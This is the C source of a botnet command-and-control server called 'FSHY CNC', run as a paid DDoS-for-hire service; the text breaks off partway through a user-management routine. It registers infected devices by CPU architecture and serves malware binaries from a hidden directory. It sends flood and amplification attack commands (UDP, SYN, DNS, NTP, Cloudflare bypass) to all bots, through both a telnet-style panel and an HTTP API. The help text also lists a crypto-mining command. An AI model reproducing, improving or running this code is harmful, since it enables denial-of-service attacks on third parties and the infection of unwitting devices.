#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <time.h>
#include <errno.h>
#include <stdarg.h>

// FSHY CNC V1 - STANDALONE PROJECT BY CARPLOVER
// NOTES - API PORT CHANGES ARE HARDCODED YOU MUST CHANGE IN 
// API HANDLER DEFAULT IS SET TO 5446.

#define IPADDR "1.1.1.1" // change ts 
#define PORT 5444                // ufw allow 5444
#define API_PORT 5446            // ufw allow 5446
#define WEBSTRESS_PORT 5445      // ufw allow 5445
#define API_KEY "Might Matter In The Feature Lol"
#define MAX_BOTS 10000
#define MAX_CLIENTS 12
#define MAX_ONGOING 2
#define BASE_DIR "/usr/lib/modules/.k86/malware"   // bins directory
#define WEBSTRESS_DIR "/usr/lib/modules/.k86/web"  // webstresser directory

#define PINK_LIGHT  "\x1b[1;38;5;206m"
#define PINK_MID    "\x1b[1;38;5;213m"
#define PINK_SOFT   "\x1b[1;38;5;219m"
#define MAGENTA     "\x1b[1;35m"
#define RED       "\x1b[1;31m"
#define GREEN     "\x1b[1;32m"
#define YELLOW    "\x1b[1;33m"
#define BLUE      "\x1b[1;34m"
#define CYAN      "\x1b[1;36m"
#define WHITE     "\x1b[1;37m"
#define DARK_GRAY "\x1b[1;30m"
#define GREY      "\x1b[0;37m"
#define RESET     "\x1b[0m"
#define CLEAR     "\e[1;1H\e[2J"

#define COLOR_CYCLE_LEN (sizeof(color_cycle)/sizeof(color_cycle[0]))

typedef struct { 
    int fd; 
    char ip[16]; 
} bot_t;

typedef struct {
    int sock;
    char user[32];
    long expiry;
    int cons;
} title_data_t;

typedef struct { 
    char target[64]; 
    char port[8]; 
    char duration[8]; 
    char method[32]; 
    char user[32]; 
    time_t start; 
    int active;
} attack_t;

struct {
    int fd;
    int authenticated;
    int rank;
} clients[MAX_CLIENTS];

const char* color_cycle[] = {
    PINK_LIGHT,
    PINK_MID,
    PINK_SOFT,
    MAGENTA,
    PINK_SOFT,
    PINK_MID,
    PINK_LIGHT
};

bot_t bots[MAX_BOTS];
attack_t ongoing[MAX_ONGOING];

int total_bots = 0;
int mipsel_bots = 0;
int x86_bots = 0;
int x64_bots = 0;
int arm_bots = 0;
int attack_count = 0;
int active_users = 0;
int rank = 0;           
int attacks_enabled = 1; 
int logging_enabled = 1;
long last_attack = 0;   // cooldown tracking - Delete this shit later

pthread_mutex_t bot_lock = PTHREAD_MUTEX_INITIALIZER;
pthread_mutex_t user_lock = PTHREAD_MUTEX_INITIALIZER;

void *title_thread(void *arg); 
void *handle_client(void *arg);
void *api_handler(void *arg);
void refresh_ongoing();
void broadcast_attack(char *cmd, char *user);
void send_msg(int sock, char *msg, ...);

void send_msg(int sock, char *msg, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, msg);
    vsnprintf(buffer, sizeof(buffer), msg, args);
    va_end(args);
    send(sock, buffer, strlen(buffer), MSG_NOSIGNAL);
}


void setup_signals() { signal(SIGPIPE, SIG_IGN); }

void set_keepalive(int sock) {
    int optval = 1, idle = 30, intvl = 10, cnt = 3;
    setsockopt(sock, SOL_SOCKET, SO_KEEPALIVE, &optval, sizeof(optval));
    setsockopt(sock, IPPROTO_TCP, TCP_KEEPIDLE, &idle, sizeof(idle));
    setsockopt(sock, IPPROTO_TCP, TCP_KEEPINTVL, &intvl, sizeof(intvl));
    setsockopt(sock, IPPROTO_TCP, TCP_KEEPCNT, &cnt, sizeof(cnt));
}

void refresh_ongoing() {
    time_t now = time(NULL);
    int active_now = 0;

    pthread_mutex_lock(&bot_lock); 

    for(int i = 0; i < MAX_ONGOING; i++) {
        if(ongoing[i].active) {
            int duration_int = atoi(ongoing[i].duration);
            
            if(now >= (ongoing[i].start + duration_int)) {
                ongoing[i].active = 0;
                memset(ongoing[i].target, 0, sizeof(ongoing[i].target));
            } else {
                active_now++;
            }
        }
    }
    
    attack_count = active_now;
    pthread_mutex_unlock(&bot_lock);
}

void show_methods(int sock) {
    send_msg(sock, "\033[2J\033[H"); 

    send_msg(sock, CYAN " [ FSHY CNC METHODS ]\r\n" RESET);
    send_msg(sock, RED       " For You Dayz Crackheads Use Udp or Udpbypass. Aplication layer Down Temp \r\n" RESET);
    send_msg(sock, DARK_GRAY " --------------------------------------------------------------------------\r\n" RESET);
    
    send_msg(sock, PINK_LIGHT " !udp/!std    "  CYAN "UDP Flood         " PINK_LIGHT "  !syn/!tcp    " CYAN "SYN Flood\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !home        "  CYAN "Resi Links        " PINK_LIGHT "  !ack         " CYAN "ACK Flood\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !udpbypass   "  CYAN "UDP Filter BP     " PINK_LIGHT "  !tcpbypass   " CYAN "Proxy BP\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !ovh/!shield "  CYAN "OVH Amp           " PINK_LIGHT "  !xmas        " CYAN "TCP Flags\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !vse/!game   "  CYAN "Valve/Games       " PINK_LIGHT "  !handshake   " CYAN "Session Stress\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !dns         "  CYAN "DNS Amp           " PINK_LIGHT "  !ntp         " CYAN "NTP Monlist\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !reflect     "  CYAN "DNS Reflection    " RESET);
    
    send_msg(sock, "\r\n" CYAN " [APPLICATION LAYER]\r\n" RESET);
    send_msg(sock, "\r\n" RED  " [CURRENTLY DISABLED]\r\n" RESET);
    send_msg(sock, DARK_GRAY " --------------------------------------------------------------------------\r\n" RESET);

    send_msg(sock, PINK_LIGHT " !http/!get   "  CYAN "GET Web Stress    " PINK_LIGHT "  !cfbypass    " CYAN "Cloudflare BP\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !https/!post "  CYAN "SSL/TLS Post      " PINK_LIGHT "  !uam         " CYAN "UAM/JS Bypass\r\n" RESET);

    send_msg(sock, "\r\n" CYAN " [ SYSTEM USAGE ]\r\n" RESET);
    send_msg(sock, DARK_GRAY " --------------------------------------------------------------------------\r\n" RESET);
    send_msg(sock, PINK_LIGHT " Format:  " GREEN "![method] [target] [port] [time]\r\n" RESET);
    send_msg(sock, PINK_LIGHT " Example: " GREEN "!syn 1.1.1.1 80 60\r\n" RESET);
    
}

void start_bins() {
    pid_t pid = fork();

    if (pid < 0) {
        perror("Fork failed");
        return;
    }

    if (pid == 0) { 
        if (chdir(BASE_DIR) != 0) {
            perror("chdir failed");
            exit(1);
        }

        printf("bins loading...\n");

        char *args[] = {"python3", "-m", "http.server", "80", NULL};
        execvp(args[0], args);

        perror("Failed to start python server");
        exit(1);
    } 
}

void start_webstresser() {
    pid_t pid = fork();

    if (pid < 0) {
        perror("Fork failed");
        return;
    }

    if (pid == 0) {
        if (chdir(WEBSTRESS_DIR) != 0) {
            perror("chdir failed");
            exit(1);
        }

        printf("webstresser loading...\n");

        char *args[] = {"python3", "app.py", NULL};
        execvp(args[0], args);

        perror("WebStresser Addr In Use");
        exit(1);
    } 
}

void update_title(int sock, char *user, long expiry, int cons) {
    refresh_ongoing();
    char title[512]; 
    
    long now = time(NULL);
    long days_left = (expiry > now) ? (expiry - now) / 86400 : 0;

    sprintf(title, "\033]0;FSHY CNC | User: %s | Exp: %ldd | Cons: %d | Bots: %d | Ongoing: %d\007", 
            user, days_left, cons, total_bots, attack_count);
    
    send(sock, title, strlen(title), MSG_NOSIGNAL);
}

void *title_thread(void *arg) {
    title_data_t *data = (title_data_t *)arg;
    int sock = data->sock;
    char user[32]; 
    strncpy(user, data->user, 31);
    long expiry = data->expiry;
    int cons = data->cons;
    free(data);

    while (1) {
        if (send(sock, NULL, 0, MSG_NOSIGNAL) == -1) {
            pthread_exit(NULL);
        }

        update_title(sock, user, expiry, cons);
        sleep(2);
    }
    return NULL;
}

void print_color_cycle(int sock, const char *text, int delay_ms) {
    static int color_index = 0;
    for (int i = 0; text[i] != '\0'; i++) {
        char ch = text[i];
        char buf[16];
        snprintf(buf, sizeof(buf), "%s%c%s", color_cycle[color_index % COLOR_CYCLE_LEN], ch, RESET);
        send_msg(sock, "%s", buf);
        color_index++;
        if (delay_ms > 0) usleep(delay_ms * 1000);
    }
}

void print_ascii_art_cycle(int sock) {
    
    send_msg(sock, "\033%%G"); 

   const char* ascii_lines[] = {
    "  __     _             _   _     _   ",
    " / _| __| |_ _  _     | \\ | |___| |_ ",
    "|  _|(_-<| ' \\| || |  |  \\| / -_)  _|",
    "|_|  /__/|_||_|\\_, |  |_|\\__\\___|\\__|",
    "               |__/                  ",
    NULL
};

    static int line_color = 0;
    for (int i = 0; ascii_lines[i] != NULL; i++) {
        send_msg(sock, "%s%s%s\r\n", color_cycle[(line_color + i) % COLOR_CYCLE_LEN], ascii_lines[i], RESET);
    }
    line_color++;
}

void broadcast_attack(char *cmd, char *user) {
    pthread_mutex_lock(&bot_lock);
    
    time_t now = time(NULL);
    
    for(int i = 0; i < MAX_ONGOING; i++) {
        if(ongoing[i].active && (now > (ongoing[i].start + atoi(ongoing[i].duration)))) {
            ongoing[i].active = 0;
            memset(&ongoing[i], 0, sizeof(attack_t));
        }
    }

    if(strcmp(cmd, "!stop") == 0 || strcmp(cmd, "stop") == 0) {
        for(int i = 0; i < MAX_ONGOING; i++) {
            ongoing[i].active = 0;
            memset(&ongoing[i], 0, sizeof(attack_t));
        }
    } else {
        char temp[1024]; 
        memset(temp, 0, 1024);
        strncpy(temp, cmd, 1023);
        
        char *m = strtok(temp, " "), *h = strtok(NULL, " "), *p = strtok(NULL, " "), *d = strtok(NULL, " ");
        
        if(m && h && p && d) {
            
            int is_duplicate = 0;
            for(int i=0; i<MAX_ONGOING; i++) {
                if(ongoing[i].active && strcmp(ongoing[i].target, h) == 0 && strcmp(ongoing[i].port, p) == 0) {
                    is_duplicate = 1;
                    break;
                }
            }

            if(!is_duplicate) {
                int idx = -1;
                for(int i=0; i<MAX_ONGOING; i++) { if(!ongoing[i].active) { idx = i; break; } }
                
                if(idx != -1) {
                    strncpy(ongoing[idx].target, h, 63); 
                    strncpy(ongoing[idx].port, p, 7);
                    strncpy(ongoing[idx].duration, d, 7); 
                    strncpy(ongoing[idx].method, m, 31);
                    strncpy(ongoing[idx].user, user, 31); 
                    ongoing[idx].start = now;
                    ongoing[idx].active = 1;
                }
            }
        }
    }

    char final_cmd[1100];
    snprintf(final_cmd, sizeof(final_cmd), "%s\n", cmd);

    for (int i = 0; i < total_bots; i++) {
        if (bots[i].fd != -1) {
            if (send(bots[i].fd, final_cmd, strlen(final_cmd), MSG_NOSIGNAL | MSG_DONTWAIT) <= 0) {
                close(bots[i].fd); 
                bots[i].fd = -1;
                
            }
        }
    }
    
    pthread_mutex_unlock(&bot_lock);
}

int get_input(int sock, char *buffer, int max_len) {
    int i = 0; unsigned char c; memset(buffer, 0, max_len);
    while (i < max_len - 1) {
        if (recv(sock, &c, 1, 0) <= 0) return -1;
        if (c == 0xff) { unsigned char junk[2]; recv(sock, junk, 2, 0); continue; }
        if (c == '\n' || c == '\r') { if (i > 0) break; else continue; }
        if (c == 127 || c == 8) { if (i > 0) { i--; send_msg(sock, "\b \b"); } continue; }
        if (c >= 32 && c <= 126) buffer[i++] = (char)tolower(c);
    }
    buffer[i] = '\0'; return i;
}

int is_blacklisted(char *ip) {

    if (strstr(ip, ".gov") || strstr(ip, ".edu") || strstr(ip, ".mil")) return 1;

    FILE *f = fopen("blacklist.conf", "r");
    if (!f) return 0;

    char line[128];
    uint32_t check_ip = ntohl(inet_addr(ip));

    while (fgets(line, sizeof(line), f)) {
        line[strcspn(line, "\r\n ")] = 0;
        if (line[0] == '#' || line[0] == '\0') continue;

        char *cidr = strtok(line, "/");
        char *mask_str = strtok(NULL, "/");

        if (cidr) {
            uint32_t net_ip = ntohl(inet_addr(cidr));
            int mask = mask_str ? atoi(mask_str) : 32;
            uint32_t netmask = (mask == 0) ? 0 : (0xFFFFFFFF << (32 - mask));

            if ((check_ip & netmask) == (net_ip & netmask)) {
                fclose(f);
                return 1;
            }
        }
    }
    fclose(f);
    return 0;
}

void logger(int sock, char *username, char *command) {
    if (!logging_enabled) return;
    
    FILE *fp = fopen("cnc.log", "a");
    if (fp != NULL) {
        time_t rawtime;
        struct tm *t;
        time(&rawtime);
        t = localtime(&rawtime);
        fprintf(fp, "[%02d/%02d %02d:%02d:%02d] %s: %s\n", 
                t->tm_mday, t->tm_mon + 1, t->tm_hour, t->tm_min, t->tm_sec, username, command);
        fclose(fp);
    }

    char alert[1024];
    snprintf(alert, sizeof(alert), "\r\n" YELLOW "[LOG] " WHITE "%s: " CYAN "%s" RESET "\r\n" CYAN "fshy@cnc" RESET ":" BLUE "~" RESET "# ", username, command);

    for (int i = 0; i < MAX_CLIENTS; i++) {
        if (clients[i].fd != -1 && clients[i].fd != sock && clients[i].rank == 2) {
            send(clients[i].fd, alert, strlen(alert), MSG_NOSIGNAL);
        }
    }
}

int check_login(char *user, char *pass, long *expiry, int *m_time, int *m_cons, int *m_rank) {
    char line[512];
    FILE *fp = fopen("db.json", "r"); 
    if (!fp) return 0;

    while (fgets(line, sizeof(line), fp)) {
        line[strcspn(line, "\r\n")] = 0;
        
        char *f_user = strtok(line, ":");
        char *f_pass = strtok(NULL, ":");
        char *f_exp  = strtok(NULL, ":");
        char *f_time = strtok(NULL, ":");
        char *f_cons = strtok(NULL, ":");
        char *f_rank = strtok(NULL, ":"); 

        if (f_user && f_pass && strcmp(f_user, user) == 0 && strcmp(f_pass, pass) == 0) {
            *expiry = (f_exp)  ? atol(f_exp) : 0;
            *m_time = (f_time) ? atoi(f_time) : 0;
            *m_cons = (f_cons) ? atoi(f_cons) : 0;
            *m_rank = (f_rank) ? atoi(f_rank) : 0; 
            
            fclose(fp);
            if (time(NULL) > *expiry) return 0; 
            return 1;
        }
    }
    fclose(fp);
    return 0;
}


void parse_query(char *req, char *key, char *out, int max_len) {
    char *p = strstr(req, key); if (!p) { out[0] = '\0'; return; }
    p += strlen(key); int i = 0;
    while (p[i] != '\0' && p[i] != ' ' && p[i] != '&' && p[i] != '\r' && p[i] != '\n' && i < max_len - 1) { out[i] = p[i]; i++; }
    out[i] = '\0';
}

void *api_handler(void *arg) {
    int srv_fd, cli_fd, opt = 1;
    struct sockaddr_in addr;
    srv_fd = socket(AF_INET, SOCK_STREAM, 0);
    setsockopt(srv_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    
    addr.sin_family = AF_INET; 
    addr.sin_addr.s_addr = INADDR_ANY; 
    addr.sin_port = htons(5446);

    if(bind(srv_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) pthread_exit(NULL); 
    listen(srv_fd, 20);
    
    while (1) {
        cli_fd = accept(srv_fd, NULL, NULL); 
        if (cli_fd < 0) continue;

        char buf[2048] = {0};
        int len = recv(cli_fd, buf, 2047, 0);
        
        if (len > 0) {
            char u[64]={0}, k[64]={0}, h[64]={0}, p[64]={0}, t[64]={0}, m[64]={0}, cmd[1024]={0};
            long exp = 0; int m_time = 0, m_cons = 0;

            parse_query(buf, "?user=", u, 64);
            parse_query(buf, "key=", k, 64);
            parse_query(buf, "host=", h, 64);
            parse_query(buf, "port=", p, 64);
            parse_query(buf, "time=", t, 64);
            parse_query(buf, "method=", m, 64);

            int m_rank; 
                if (u[0] != '\0' && k[0] != '\0' && check_login(u, k, &exp, &m_time, &m_cons, &m_rank)) {
                int req_t = atoi(t);
                int running = 0;
                
                refresh_ongoing(); 
                for(int i=0; i<MAX_ONGOING; i++) {
                    if(ongoing[i].active && strcmp(ongoing[i].user, u) == 0) running++;
                }

                if (req_t > m_time) {
                    char *resp = "HTTP/1.1 400 Bad Request\r\n\r\n{\"status\":\"error\",\"msg\":\"Exceeds Time Limit\"}\r\n";
                    send(cli_fd, resp, strlen(resp), 0);
                } else if (running >= m_cons) {
                    char *resp = "HTTP/1.1 400 Bad Request\r\n\r\n{\"status\":\"error\",\"msg\":\"Max Concurrents Reached\"}\r\n";
                    send(cli_fd, resp, strlen(resp), 0);
                } else {
                    sprintf(cmd, "!%s %s %s %s", (m[0] == '!') ? &m[1] : m, h, p, t);
                    broadcast_attack(cmd, u);
                    
                    char *resp = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"status\":\"success\",\"msg\":\"Attack Sent\"}\r\n";
                    send(cli_fd, resp, strlen(resp), 0);
                }
            } else {
                char *resp = "HTTP/1.1 403 Forbidden\r\n\r\n{\"status\":\"error\",\"msg\":\"Auth Failed\"}\r\n";
                send(cli_fd, resp, strlen(resp), 0);
            }
        }
        close(cli_fd);
    }
}

void show_home(int sock, char *user, long expiry, int cons) {
    char count_line[1024]; 
    
    update_title(sock, user, expiry, cons);
    
    send_msg(sock, "\033[2J\033[H");

    print_ascii_art_cycle(sock);

    sprintf(count_line, 
        "\r\n" WHITE "[" CYAN "Total" WHITE "]" GREEN " %-5d " 
        WHITE "[" CYAN "Mpsl" WHITE "]" GREEN " %-4d " 
        WHITE "[" CYAN "x86" WHITE "]" GREEN " %-4d " 
        WHITE "[" CYAN "x64" WHITE "]" GREEN " %-4d " 
        WHITE "[" CYAN "ARM" WHITE "]" GREEN " %-4d" RESET "\r\n", 
        total_bots, mipsel_bots, x86_bots, x64_bots, arm_bots);

    send_msg(sock, count_line);
    
    send_msg(sock, "------------------------------------------------------\r\n"
                   WHITE " Commands: " CYAN "help, methods, ongoing, plan, cls, exit" RESET "\r\n");
}

void show_contact(int sock) {
    send_msg(sock, CYAN "Discord.gg/fshysrc" RESET);
    send_msg(sock, CYAN "Telegram - t.me/FshyCnc\r\n" RESET);
    send_msg(sock, CYAN "Tiktok - Carp_lover420\r\n" RESET);
}

void show_help(int sock) {
    send_msg(sock, "\033[2J\033[H\r\n");
    send_msg(sock, CYAN " --- CLIENT COMMANDS ---\r\n" RESET);
    send_msg(sock, PINK_LIGHT " methods    " WHITE "Show attack methods\r\n");
    send_msg(sock, PINK_LIGHT " bots       " WHITE "Show bot count and dist\r\n");
    send_msg(sock, PINK_LIGHT " ongoing    " WHITE "Show active attacks\r\n");
    send_msg(sock, PINK_LIGHT " plan       " WHITE "Show account info\r\n");
    send_msg(sock, PINK_LIGHT " passwd     " WHITE "[old] [new] Change pass\r\n");
    send_msg(sock, PINK_LIGHT " cls/exit   " WHITE "Clear screen / Logout\r\n\r\n");

    send_msg(sock, CYAN " --- OWNER CONTROL ---\r\n" RESET);
    send_msg(sock, PINK_LIGHT " !stop      " WHITE "Emergency stop attacks\r\n");
    send_msg(sock, PINK_LIGHT " attacks    " WHITE "[on/off] Global toggle\r\n");
    send_msg(sock, PINK_LIGHT " mine       " WHITE "[wallet] [pool] Start\r\n");
    send_msg(sock, PINK_LIGHT " removebot  " WHITE "[ID] Kill specific bot\r\n\r\n");

    send_msg(sock, CYAN " --- ADMIN MANAGEMENT ---\r\n" RESET);
    send_msg(sock, PINK_LIGHT " adduser    " WHITE "[u][p][d][t][c][r]\r\n");
    send_msg(sock, PINK_LIGHT " removeuser " WHITE "[user] Delete account\r\n");
    send_msg(sock, PINK_LIGHT " logs       " WHITE "[on/off/view/clear]\r\n");
    send_msg(sock, PINK_LIGHT " removeall  " WHITE "Wipe database\r\n\r\n");
}
                         
// lowkey just needed to add this so you can use !update so dont mind it...

void *handle_client(void *arg) {
    int sock = *(int *)arg; 
    char buf[1024], user[32], pass[32], check[128] = {0};
    int is_authenticated = 0; 
    int bot_index = -1;

    int p_time = 0, p_cons = 0;
    long p_expiry = 0;

    set_keepalive(sock);
    struct sockaddr_in addr;
    socklen_t addr_len = sizeof(addr);
    getpeername(sock, (struct sockaddr *)&addr, &addr_len);
    char *current_ip = inet_ntoa(addr.sin_addr);

    struct timeval tv = {5, 0}; 
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof(tv));
    int r = recv(sock, check, 127, MSG_PEEK);

    if (r > 0 && strstr(check, "BUILD:")) {
        pthread_mutex_lock(&bot_lock);
        int is_dupe = 0;
        for (int i = 0; i < total_bots; i++) {
            if (bots[i].fd != -1 && strcmp(bots[i].ip, current_ip) == 0) { is_dupe = 1; break; }
        }
        if (is_dupe) { pthread_mutex_unlock(&bot_lock); goto silent_exit; }

        if (total_bots < MAX_BOTS) {
            bot_index = total_bots;
            bots[bot_index].fd = sock;
            strncpy(bots[bot_index].ip, current_ip, 15);
            if(strstr(check, "mipsel")) mipsel_bots++;
            else if(strstr(check, "arm")) arm_bots++;
            else if(strstr(check, "x86")) x86_bots++;
            else if(strstr(check, "x64")) x64_bots++;
            total_bots++;
        }
        pthread_mutex_unlock(&bot_lock);
        recv(sock, check, 127, 0); 
        while(1) { if(send(sock, "\0", 1, MSG_NOSIGNAL) == -1) break; sleep(60); }
        pthread_mutex_lock(&bot_lock);
        if (total_bots > 0) {
            if(strstr(check, "mipsel")) mipsel_bots--;
            else if(strstr(check, "arm")) arm_bots--;
            else if(strstr(check, "x86")) x86_bots--;
            else if(strstr(check, "x64")) x64_bots--;
            if (bot_index != -1) bots[bot_index].fd = -1;
            total_bots--;
        }
        pthread_mutex_unlock(&bot_lock);
        goto silent_exit; 
    }

    tv.tv_sec = 0;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof(tv));
    send_msg(sock, "\033[2J\033[H" RED "Username: " RESET); 
    if (get_input(sock, user, 32) <= 0) goto cleanup;
    send_msg(sock, RED "Password: \x1b[8m" RESET); 
    if (get_input(sock, pass, 32) <= 0) goto cleanup;
    send_msg(sock, "\x1b[28m\r\n"); 

   if (!check_login(user, pass, &p_expiry, &p_time, &p_cons, &rank)) {

      send_msg(sock, RED "Invalid Credentials.\r\n" RESET); 
      goto cleanup; 
   }

   pthread_mutex_lock(&user_lock);
   active_users++;
   is_authenticated = 1;
   pthread_mutex_unlock(&user_lock);

   show_home(sock, user, p_expiry, p_cons);

   title_data_t *tdata = malloc(sizeof(title_data_t));
   tdata->sock = sock;
   strncpy(tdata->user, user, 31);
   tdata->expiry = p_expiry;
   tdata->cons = p_cons;

   pthread_t tid;
   pthread_create(&tid, NULL, title_thread, (void *)tdata);

        while(1) {
        send_msg(sock, CYAN "fshy@cnc" RESET ":" BLUE "~" RESET "# ");
        if (get_input(sock, buf, 1024) <= 0) break;

        logger(sock, user, buf); 

        if (strcasecmp(buf, "methods") == 0 || strcasecmp(buf, "m") == 0) {
            show_methods(sock);
        }
                else if (strcmp(buf, "clearlogs") == 0 || strcmp(buf, "clogs") == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] " WHITE "Admin privileges required.\r\n" RESET);
            } else {
                FILE *f = fopen("cnc.log", "w");
                if (f) {
                    fclose(f);
                    send_msg(sock, GREEN " [ + ] " WHITE "Activity logs wiped successfully.\r\n" RESET);
                }
            }
        }
        else if (strncmp(buf, "passwd ", 7) == 0) {
            char *old_p = strtok(buf + 7, " ");
            char *new_p = strtok(NULL, " ");

            if (!old_p || !new_p) {
                send_msg(sock, YELLOW " Usage: " WHITE "passwd [current] [new]\r\n" RESET);
            } else if (strcmp(old_p, pass) != 0) {
                send_msg(sock, RED " [ ! ] " WHITE "Current password incorrect.\r\n" RESET);
            } else if (strlen(new_p) < 4) {
                send_msg(sock, RED " [ ! ] " WHITE "New password too short (min 4).\r\n" RESET);
            } else {
                FILE *f = fopen("db.json", "r");
                FILE *temp = fopen("db.tmp", "w");
                if (f && temp) {
                    char line[512];
                    while (fgets(line, sizeof(line), f)) {
                        char l_copy[512]; strcpy(l_copy, line);
                        char *l_user = strtok(l_copy, ":");
                        if (l_user && strcmp(l_user, user) == 0) {
                            fprintf(temp, "%s:%s:%ld:%d:%d:%d\n", user, new_p, p_expiry, p_time, p_cons, rank);
                            strcpy(pass, new_p);
                        } else {
                            fprintf(temp, "%s", line);
                        }
                    }
                    fclose(f); fclose(temp);
                    remove("db.json"); rename("db.tmp", "db.json");
                    send_msg(sock, GREEN " [ + ] " WHITE "Password successfully updated.\r\n" RESET);
                }
            }
        }
        else if (strcmp(buf, "attacks off") == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] Admin privileges required.\r\n" RESET);
            } else {
                attacks_enabled = 0;
                send_msg(sock, RED " [ ! ] GLOBAL ATTACKS DISABLED.\r\n" RESET);
            }
        }
        else if (strcmp(buf, "attacks on") == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] Admin privileges required.\r\n" RESET);
            } else {
                attacks_enabled = 1;
                send_msg(sock, GREEN " [ ! ] GLOBAL ATTACKS ENABLED.\r\n" RESET);
            }
        }
        else if (strcasecmp(buf, "contact") == 0 || strcasecmp(buf, "c") == 0) {
            show_contact(sock);
        }
        else if (strcmp(buf, "viewlogs") == 0 || strcmp(buf, "logs") == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] Admin privileges required.\r\n" RESET);
            } else {
                send_msg(sock, YELLOW "\r\n --- RECENT CNC ACTIVITY ---\r\n" RESET);
                system("tail -n 20 cnc.log > .tmp_logs");
                FILE *f = fopen(".tmp_logs", "r");
                if (f) {
                    char line[512];
                    while (fgets(line, sizeof(line), f)) {
                        send_msg(sock, WHITE " %s" RESET, line);
                    }
                    fclose(f);
                } else {
                    send_msg(sock, RED " No logs found.\r\n" RESET);
                }
                send_msg(sock, "\r\n");
            }
        }
        else if (strcmp(buf, "logs on") == 0) {
            if (rank < 2) send_msg(sock, RED " [ ! ] Admin required.\r\n" RESET);
            else { logging_enabled = 1; send_msg(sock, GREEN " [ + ] Master Logging Enabled.\r\n" RESET); }
        }
        else if (strcmp(buf, "logs off") == 0) {
            if (rank < 2) send_msg(sock, RED " [ ! ] Admin required.\r\n" RESET);
            else { logging_enabled = 0; send_msg(sock, RED " [ - ] Master Logging Disabled.\r\n" RESET); }
        }
        else if (strcmp(buf, "help") == 0 || strcmp(buf, "?") == 0) {
            show_help(sock);
        }
        else if (strcmp(buf, "clear") == 0 || strcmp(buf, "cls") == 0) {
            send_msg(sock, "\033[2J\033[H");
            show_home(sock, user, p_expiry, p_cons);
        }
                else if (strcmp(buf, "ongoing") == 0 || strcmp(buf, "attacks") == 0) {
            refresh_ongoing();
            send_msg(sock, CYAN "\r\n Ongoing Fshy CnC Attacks:\r\n" RESET);
            send_msg(sock, DARK_GRAY " ------------------------------------------------------------\r\n" RESET);
            int found = 0;
            for(int i=0; i<MAX_ONGOING; i++) {
                if(ongoing[i].active) {
                    send_msg(sock, WHITE " [%s] " YELLOW "%s:%s " WHITE "by " GREEN "%s\r\n", 
                            ongoing[i].method, ongoing[i].target, ongoing[i].port, ongoing[i].user);
                    found = 1;
                }
            }
            if(!found) send_msg(sock, DARK_GRAY " No active attacks found.\r\n" RESET);
            send_msg(sock, "\r\n");
        }
        else if (strcmp(buf, "plan") == 0 || strcmp(buf, "myplan") == 0) {
            char exp_buf[64];
            time_t exp_time = (time_t)p_expiry;
            
            if (p_expiry >= 4000000000) {
                strcpy(exp_buf, "LIFETIME");
            } else {
                struct tm *t = localtime(&exp_time);
                strftime(exp_buf, sizeof(exp_buf), "%Y-%m-%d %H:%M", t);
            }

            send_msg(sock, "\033[2J\033[H");
            send_msg(sock, "\r\n");
            send_msg(sock, CYAN "  ╔══════════════════════════════════════════════════\r\n");
            send_msg(sock, CYAN "  ║ " WHITE "              SUBSCRIPTION DETAILS               " CYAN "\r\n");
            send_msg(sock, CYAN "  ╠══════════════════════════════════════════════════\r\n");
            
            if (rank == 2) {
                send_msg(sock, CYAN "  ║ " WHITE " Rank      : " RED "[ ADMINISTRATOR ]" WHITE "                  " CYAN "\r\n");
            } else if (rank == 1) {
                send_msg(sock, CYAN "  ║ " WHITE " Rank      : " YELLOW "[ ★ VIP MEMBER ★ ]" WHITE "                    " CYAN "\r\n");
            } else {
                send_msg(sock, CYAN "  ║ " WHITE " Rank      : " WHITE "[ STANDARD USER ]" WHITE "                   " CYAN "\r\n");
            }

            send_msg(sock, CYAN "  ║ " WHITE " Username  : " GREEN "%-33s" CYAN "   \r\n", user);
            send_msg(sock, CYAN "  ║ " WHITE " Max Time  : " GREEN "%-7d" WHITE " seconds" WHITE "                     " CYAN "\r\n", p_time);
            send_msg(sock, CYAN "  ║ " WHITE " Concurrent: " GREEN "%-2d" WHITE " active slots" WHITE "                    " CYAN "\r\n", p_cons);
            send_msg(sock, CYAN "  ║ " WHITE " Expiration: " RED "%-33s" CYAN "   \r\n", exp_buf);
            send_msg(sock, CYAN "  ╚══════════════════════════════════════════════════\r\n\r\n");
        }
        else if (strcmp(buf, "bots") == 0 || strcmp(buf, "count") == 0) {
            send_msg(sock, GREEN " Total: %d | Mips: %d | Arm: %d | x64: %d | x86: %d\r\n" RESET, total_bots, mipsel_bots, arm_bots, x64_bots, x86_bots);
        }
        else if (strncmp(buf, "adduser ", 8) == 0) {
            if (rank < 2) {
                send_msg(sock, RED " [ ! ] " WHITE "Admin privileges required.\r\n" RESET);
            } else {
                char *nu = strtok(buf + 8, " ");
                char *np = strtok(NULL, " ");
                char *nd = strtok(NULL, " ");
                char *nt = strtok(NULL, " ");
                char *nc = strtok(NULL, " ");
                char *nr = strtok(NULL, " ");
                
                if (nu && np && nd && nt && nc && nr) {
                    FILE *f = fopen("db.json", "a");
                    if (f) {
                        long exp = (atol(nd) == 0) ? 4070908800 : (time(NULL) + (atol(nd) * 86400));
                        fprintf(f, "%s:%s:%ld:%d:%d:%d\n", nu, np, exp, atoi(nt), atoi(nc), atoi(nr));
                        fclose(f);
